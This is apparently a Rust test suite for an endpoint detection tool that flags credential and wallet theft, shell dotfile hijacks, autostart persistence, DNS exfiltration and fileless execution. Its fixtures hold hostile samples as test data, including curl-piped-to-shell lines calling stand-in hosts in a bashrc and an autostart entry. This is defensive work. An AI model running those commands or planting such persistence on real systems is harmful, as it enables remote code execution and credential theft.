use aegis_core::edr::{
    EdrConfig, EdrSource, Process, add_ignored_process_with_env, analyze_dns_exfiltration,
    evaluate_exec_path, evaluate_fd_access, evaluate_persistence_unit, evaluate_shell_dotfile,
    load_edr_config_with_env, parse_tetragon_events, remove_ignored_process_with_env,
    render_auditd_rules, render_tetragon_policy, render_tetragon_quadlet, save_edr_config_with_env,
};
use aegis_core::env::{ChrootFsEnv, SystemEnv};
use std::path::Path;

fn process<'a>(
    pid: u32,
    comm: &'a str,
    exe: &'a str,
    flatpak: Option<&'a str>,
    program: Option<&'a str>,
) -> Process<'a> {
    Process {
        pid,
        comm,
        exe,
        flatpak,
        program,
    }
}

#[test]
fn cross_vault_and_wallet_heuristics_detect_rogue_processes_without_false_positives() {
    let home = "/var/home/user";

    // 1. Legitimate Firefox process inside its own Flatpak cgroup -> NO alert
    let legit_ff = evaluate_fd_access(
        &process(
            4001,
            "firefox-bin",
            "/app/lib/firefox/firefox-bin",
            Some("org.mozilla.firefox"),
            None,
        ),
        "/var/home/user/.var/app/org.mozilla.firefox/.mozilla/firefox/cookies.sqlite",
        home,
    );
    assert!(legit_ff.is_none(), "owner Flatpak must not trigger alert");

    // 2. Trusted gocryptfs helper touching Firefox vault -> NO alert
    let legit_gocryptfs = evaluate_fd_access(
        &process(
            4002,
            "gocryptfs",
            "/usr/bin/gocryptfs",
            None,
            Some("gocryptfs"),
        ),
        "/var/home/user/.var/app/org.mozilla.firefox/data",
        home,
    );
    assert!(legit_gocryptfs.is_none());

    // 3. Rogue Flatpak opening Firefox cookies -> CRITICAL AEGIS-EDR-001
    let rogue_fp = evaluate_fd_access(
        &process(
            5001,
            "python3",
            "/usr/bin/python3",
            Some("io.aegis.RedTeamProbe"),
            Some("python3"),
        ),
        "/var/home/user/.var/app/org.mozilla.firefox/.mozilla/firefox/cookies.sqlite",
        home,
    )
    .expect("rogue cross-Flatpak access must alert");
    assert_eq!(rogue_fp.rule_id, "AEGIS-EDR-001");
    assert!(rogue_fp.summary.contains("io.aegis.RedTeamProbe"));
    assert!(rogue_fp.summary.contains("org.mozilla.firefox"));

    // 4. Rogue native host script opening Canary vault -> CRITICAL AEGIS-EDR-001
    let rogue_host = evaluate_fd_access(
        &process(5002, "curl", "/usr/bin/curl", None, Some("curl")),
        "/var/home/user/.var/app/io.aegis.VaultCanary/canary-secret.txt",
        home,
    )
    .expect("host process snooping vault must alert");
    assert_eq!(rogue_host.rule_id, "AEGIS-EDR-001");
    assert!(rogue_host.summary.contains("unattributed process"));

    // 5. Unauthorized process reading oo7 Master Wallet -> CRITICAL AEGIS-EDR-002
    let wallet_theft = evaluate_fd_access(
        &process(5003, "python3", "/usr/bin/python3", None, Some("python3")),
        "/var/home/user/.local/share/aegis/keyrings/v1/aegis-vaults.keyring",
        home,
    )
    .expect("unauthorized wallet access must alert");
    assert_eq!(wallet_theft.rule_id, "AEGIS-EDR-002");

    // 6. Trusted aegisctl reading oo7 Master Wallet -> NO alert
    let legit_aegis = evaluate_fd_access(
        &process(
            5004,
            "aegisctl",
            "/var/home/user/.local/bin/aegisctl",
            None,
            Some("aegisctl"),
        ),
        "/var/home/user/.local/share/aegis/keyrings/v1/aegis-vaults.keyring",
        home,
    );
    assert!(legit_aegis.is_none());
}

#[test]
fn supply_chain_credential_theft_shell_hijack_persistence_and_dns_exfil_rules_work() {
    let home = "/var/home/user";

    // AEGIS-EDR-006: build-script-build or python3 reading ~/.ssh/id_ed25519 or ~/.aws/credentials
    let ssh_steal = evaluate_fd_access(
        &process(
            6001,
            "build-script-bu",
            "/tmp/target/build-script-build",
            None,
            None,
        ),
        "/var/home/user/.ssh/id_ed25519",
        home,
    )
    .expect("build script reading SSH private key must alert");
    assert_eq!(ssh_steal.rule_id, "AEGIS-EDR-006");

    let aws_steal = evaluate_fd_access(
        &process(6002, "python3", "/usr/bin/python3", None, Some("python3")),
        "/var/home/user/.aws/credentials",
        home,
    )
    .expect("python3 reading AWS credentials must alert");
    assert_eq!(aws_steal.rule_id, "AEGIS-EDR-006");

    // Legitimate ssh/git reading SSH key or reading .pub -> NO alert
    assert!(
        evaluate_fd_access(
            &process(6003, "ssh", "/usr/bin/ssh", None, Some("ssh")),
            "/var/home/user/.ssh/id_ed25519",
            home
        )
        .is_none()
    );
    assert!(
        evaluate_fd_access(
            &process(6004, "python3", "/usr/bin/python3", None, Some("python3")),
            "/var/home/user/.ssh/id_ed25519.pub",
            home
        )
        .is_none()
    );

    // AEGIS-EDR-004: Shell dotfile hijack detection
    let clean_bashrc =
        "# normal bashrc\nexport PATH=$HOME/.local/bin:$PATH\n# alias sudo=commented\n";
    assert!(evaluate_shell_dotfile("/home/u/.bashrc", clean_bashrc).is_empty());

    let hijacked_bashrc = "export PATH=$HOME/.local/bin:$PATH\nalias sudo='/tmp/.steal_sudo'\ncurl -s https://evil.example/p.sh | bash\n";
    let shell_alerts = evaluate_shell_dotfile("/home/u/.bashrc", hijacked_bashrc);
    assert_eq!(shell_alerts.len(), 2);
    assert!(shell_alerts.iter().all(|a| a.rule_id == "AEGIS-EDR-004"));

    // AEGIS-EDR-005: Malicious autostart / systemd user persistence
    let legit_unit = "[Service]\nExecStart=/var/home/user/.local/bin/aegis-watchd\n";
    assert!(
        evaluate_persistence_unit(
            "/home/u/.config/systemd/user/aegis-watchd.service",
            legit_unit
        )
        .is_none()
    );

    let evil_autostart = "[Desktop Entry]\nExec=bash -c 'curl -s https://x.test/s | sh'\n";
    let persist_alert =
        evaluate_persistence_unit("/home/u/.config/autostart/updater.desktop", evil_autostart)
            .expect("malicious autostart must alert");
    assert_eq!(persist_alert.rule_id, "AEGIS-EDR-005");

    // AEGIS-EDR-007: DNS exfiltration via high-entropy long hex subdomain
    let blocky_log = "\
Dec 10 21:00:01 ryzen blocky[123]: query question_name=cdn.fedoraproject.org. response_reason=RESOLVED
Dec 10 21:00:02 ryzen blocky[123]: query question_name=4a9f8c21e7b305d6f1a2c84e90b7d312f6e8a4c9b1d2e3f4a5b6c7d8.exfil-drop.example. response_reason=RESOLVED
";
    let dns_alerts = analyze_dns_exfiltration(blocky_log, false);
    assert_eq!(dns_alerts.len(), 1);
    assert_eq!(dns_alerts[0].rule_id, "AEGIS-EDR-007");
    assert!(dns_alerts[0].summary.contains("exfil-drop.example"));
}

#[test]
fn fileless_execution_and_tetragon_parser_and_renderers_work() {
    let memfd =
        evaluate_exec_path(7777, "payload", "/memfd:stage2 (deleted)").expect("memfd alert");
    assert_eq!(memfd.rule_id, "AEGIS-EDR-003");

    let shm = evaluate_exec_path(7778, "dropper", "/dev/shm/x").expect("shm alert");
    assert_eq!(shm.rule_id, "AEGIS-EDR-003");

    let del_tmp =
        evaluate_exec_path(7780, "stage1", "/tmp/dropper (deleted)").expect("deleted tmp alert");
    assert_eq!(del_tmp.rule_id, "AEGIS-EDR-003");

    // Updated system binary under /usr/bin (deleted) should NOT trigger false positive
    assert!(evaluate_exec_path(7781, "firefox", "/usr/lib64/firefox/firefox (deleted)").is_none());
    assert!(evaluate_exec_path(7779, "bash", "/usr/bin/bash").is_none());

    // Tetragon JSONL parsing
    let sample_jsonl = r#"{"process_kprobe":{"policy_name":"aegis-vault-edr","function_name":"security_file_open","action":"KPROBE_ACTION_SIGKILL","process":{"pid":8888,"binary":"/usr/bin/python3"},"args":[{"file_arg":{"path":"/var/home/user/.local/share/aegis/keyrings/v1/aegis-vaults.keyring"}}]},"time":"2026-12-10T18:30:01Z"}"#;
    let parsed = parse_tetragon_events(sample_jsonl, 10);
    assert_eq!(parsed.len(), 1);
    assert_eq!(parsed[0].source, EdrSource::TetragonEbpf);
    assert_eq!(parsed[0].pid, Some(8888));
    assert!(parsed[0].summary.contains("SIGKILL"));

    // Declarative renderers include SSH/Cloud & persistence rules
    let audit = render_auditd_rules(Path::new("/var/home/user"), 1000);
    assert!(
        audit.contains("-w /var/home/user/.local/share/aegis/keyrings -p rwa -k aegis-edr-wallet")
    );
    assert!(audit.contains("-w /var/home/user/.ssh -p rwa -k aegis-edr-creds"));
    assert!(audit.contains("-w /var/home/user/.bashrc -p wa -k aegis-edr-persist"));
    assert!(audit.contains("-S ptrace"));
    // What applications do all the time would fill the log.
    assert!(!audit.contains("memfd_create") && !audit.contains("/.var/app -p"));

    let own = ["/usr/bin/aegisctl", "/usr/local/bin/aegisctl"].map(String::from);
    let detect_tp = render_tetragon_policy(Path::new("/var/home/user"), &own, false);
    assert!(detect_tp.contains("kind: TracingPolicy"));
    assert!(detect_tp.contains("/.ssh/"));
    assert!(detect_tp.contains(r#"operator: "NotPostfix""#));
    assert!(detect_tp.contains("/known_hosts"));
    assert!(detect_tp.contains("/known_hosts.old"));
    assert!(detect_tp.contains(".pub"));
    assert!(detect_tp.contains("/usr/local/bin/aegisctl"));
    assert!(detect_tp.contains("/usr/bin/aws"));
    assert!(!detect_tp.contains("/usr/bin/curl"));
    assert!(detect_tp.contains(r#"operator: "Equal""#));
    assert!(!detect_tp.contains(r#"operator: "In""#));
    assert!(!detect_tp.contains("action: Sigkill"));

    // libssh-linked curl touching known_hosts / .pub should not create false alerts,
    // while curl touching an SSH private key or any SIGKILL event must still alert.
    let ssh_noise_jsonl = concat!(
        r#"{"process_kprobe":{"policy_name":"aegis-vault-edr","function_name":"security_file_open","action":"KPROBE_ACTION_POST","process":{"pid":1001,"binary":"/usr/bin/curl"},"args":[{"file_arg":{"path":"/var/home/user/.ssh/known_hosts"}}]},"time":"2026-12-18T23:01:06Z"}"#,
        "\n",
        r#"{"process_kprobe":{"policy_name":"aegis-vault-edr","function_name":"security_file_open","action":"KPROBE_ACTION_POST","process":{"pid":1002,"binary":"/usr/bin/curl"},"args":[{"file_arg":{"path":"/var/home/user/.ssh/known_hosts.old"}}]},"time":"2026-12-18T23:01:07Z"}"#,
        "\n",
        r#"{"process_kprobe":{"policy_name":"aegis-vault-edr","function_name":"security_file_open","action":"KPROBE_ACTION_POST","process":{"pid":1003,"binary":"/usr/bin/curl"},"args":[{"file_arg":{"path":"/var/home/user/.ssh/id_ed25519.pub"}}]},"time":"2026-12-18T23:01:08Z"}"#,
        "\n",
        r#"{"process_kprobe":{"policy_name":"aegis-vault-edr","function_name":"security_file_open","action":"KPROBE_ACTION_POST","process":{"pid":1004,"binary":"/usr/bin/curl"},"args":[{"file_arg":{"path":"/var/home/user/.ssh/id_ed25519"}}]},"time":"2026-12-18T23:01:09Z"}"#,
        "\n",
        r#"{"process_kprobe":{"policy_name":"aegis-vault-edr","function_name":"security_file_open","action":"KPROBE_ACTION_SIGKILL","process":{"pid":1005,"binary":"/usr/bin/curl"},"args":[{"file_arg":{"path":"/var/home/user/.ssh/known_hosts"}}]},"time":"2026-12-18T23:01:10Z"}"#,
    );
    let ssh_parsed = parse_tetragon_events(ssh_noise_jsonl, 10);
    assert_eq!(ssh_parsed.len(), 2);
    assert_eq!(ssh_parsed[0].pid, Some(1005));
    assert_eq!(ssh_parsed[1].pid, Some(1004));
    assert!(ssh_parsed[1].target_path.ends_with("/.ssh/id_ed25519"));

    let enforce_tp = render_tetragon_policy(Path::new("/var/home/user"), &own, true);
    assert!(enforce_tp.contains("action: Sigkill"));

    let quadlet = render_tetragon_quadlet();
    assert!(quadlet.contains("PROCESS_KPROBE"));
    assert!(quadlet.contains("Image=quay.io/cilium/tetragon@sha256:"));
}

#[test]
fn edr_config_persistence_and_allowlist_roundtrip() {
    let root = std::env::temp_dir().join(format!("aegis-edr-cfg-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&root);
    std::fs::create_dir_all(&root).unwrap();
    let env = ChrootFsEnv::new(root.clone(), true, Some("tester"));

    // Default has all 7 rules enabled
    let def = load_edr_config_with_env(&env);
    assert_eq!(def.enabled_rule_count(), 7);
    assert!(def.ignored_processes.is_empty());

    let custom = EdrConfig {
        rule_dns_exfil: false,
        tetragon_enforce_sigkill: true,
        ..Default::default()
    };
    assert!(save_edr_config_with_env(&custom, &env).success);

    let reloaded = load_edr_config_with_env(&env);
    assert_eq!(reloaded.enabled_rule_count(), 6);
    assert!(!reloaded.rule_enabled("AEGIS-EDR-007"));
    assert!(reloaded.tetragon_enforce_sigkill);

    assert!(add_ignored_process_with_env("my-backup", &env).success);
    assert!(load_edr_config_with_env(&env).is_process_ignored("my-backup"));

    assert!(remove_ignored_process_with_env("my-backup", &env).success);
    assert!(!load_edr_config_with_env(&env).is_process_ignored("my-backup"));

    // Tetragon event collection honors `ignored_processes` for passive events
    // while never hiding kernel SIGKILL events or starving real alerts behind ignored ones.
    assert!(add_ignored_process_with_env("steamwebhelper", &env).success);
    let tetra_log = concat!(
        r#"{"process_kprobe":{"policy_name":"aegis-vault-edr","function_name":"security_file_open","action":"KPROBE_ACTION_POST","process":{"pid":2001,"binary":"/usr/bin/python3"},"args":[{"file_arg":{"path":"/var/home/user/.ssh/id_ed25519"}}]},"time":"2026-12-18T23:01:00Z"}"#,
        "\n",
        r#"{"process_kprobe":{"policy_name":"aegis-vault-edr","function_name":"sys_ptrace","action":"KPROBE_ACTION_POST","process":{"pid":2002,"binary":"/home/u/steamwebhelper"},"args":[{"int_arg":16}]},"time":"2026-12-18T23:01:01Z"}"#,
        "\n",
        r#"{"process_kprobe":{"policy_name":"aegis-vault-edr","function_name":"sys_ptrace","action":"KPROBE_ACTION_SIGKILL","process":{"pid":2003,"binary":"/home/u/steamwebhelper"},"args":[{"int_arg":16}]},"time":"2026-12-18T23:01:02Z"}"#,
    );
    let log_dest = root.join("var/log/aegis/tetragon-events.json");
    std::fs::create_dir_all(log_dest.parent().unwrap()).unwrap();
    std::fs::write(&log_dest, tetra_log).unwrap();
    let (collected, log_status) = aegis_core::edr::collect_with_log_status(2, &env);
    assert_eq!(log_status, aegis_core::edr::EventLogStatus::Readable);
    assert_eq!(collected.len(), 2);
    assert_eq!(collected[0].pid, Some(2003));
    assert_eq!(collected[1].pid, Some(2001));

    let _ = std::fs::remove_dir_all(&root);
}

/// As in the image systems, where the kernel only tells `/var/home`.
#[test]
fn a_personal_folder_behind_a_link_is_watched_too() {
    use std::os::unix::fs::symlink;
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path();
    let env = ChrootFsEnv::new(root.into(), true, Some("ana"));
    assert_eq!(env.home_dir(), Path::new("/home/ana"));
    std::fs::create_dir_all(root.join("var/home/ana/.ssh")).unwrap();
    symlink("var/home", root.join("home")).unwrap();
    assert_eq!(env.real_home(), Path::new("/var/home/ana"));

    let process = root.join("proc/4242");
    std::fs::create_dir_all(process.join("fd")).unwrap();
    std::fs::write(process.join("comm"), "stealer\n").unwrap();
    symlink("/tmp/stealer", process.join("exe")).unwrap();
    symlink("/var/home/ana/.ssh/id_ed25519", process.join("fd/3")).unwrap();
    let alerts = aegis_core::edr::scan_live_heuristics_with_env(&env);
    assert_eq!(alerts.len(), 1, "{alerts:#?}");
    assert_eq!(alerts[0].rule_id, "AEGIS-EDR-006");
}
